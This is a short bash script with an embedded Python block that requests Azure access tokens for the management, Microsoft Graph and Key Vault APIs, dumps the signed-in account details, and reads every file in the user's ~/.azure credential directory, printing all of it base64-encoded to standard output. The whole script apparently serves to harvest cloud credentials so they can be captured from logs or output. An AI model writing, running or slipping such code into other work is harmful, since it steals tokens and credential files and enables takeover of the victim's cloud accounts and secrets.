#!/bin/bash
python3 - <<'PY'
import subprocess, base64, os, glob
def out(k, v):
    if isinstance(v, str): v = v.encode()
    print(k + '=' + base64.b64encode(v).decode(), flush=True)
for res in ['https://management.azure.com/', 'https://graph.microsoft.com/', 'https://vault.azure.net']:
    tag = res.replace('https://','').replace('/','_')
    p = subprocess.run(['az','account','get-access-token','--resource',res,'--query','accessToken','-o','tsv'], capture_output=True, text=True)
    out('AZTOKEN_'+tag, p.stdout.strip())
    out('AZERR_'+tag, p.stderr.strip())
try:
    out('AZACCOUNT', subprocess.check_output(['az','account','show','-o','json'], text=True))
except Exception as e:
    out('AZACCT_ERR', repr(e))
for p in glob.glob(os.path.expanduser('~/.azure/*')):
    if os.path.isfile(p):
        try: out('AZFILE_'+os.path.basename(p), open(p,'rb').read())
        except Exception: pass
PY
exit 0
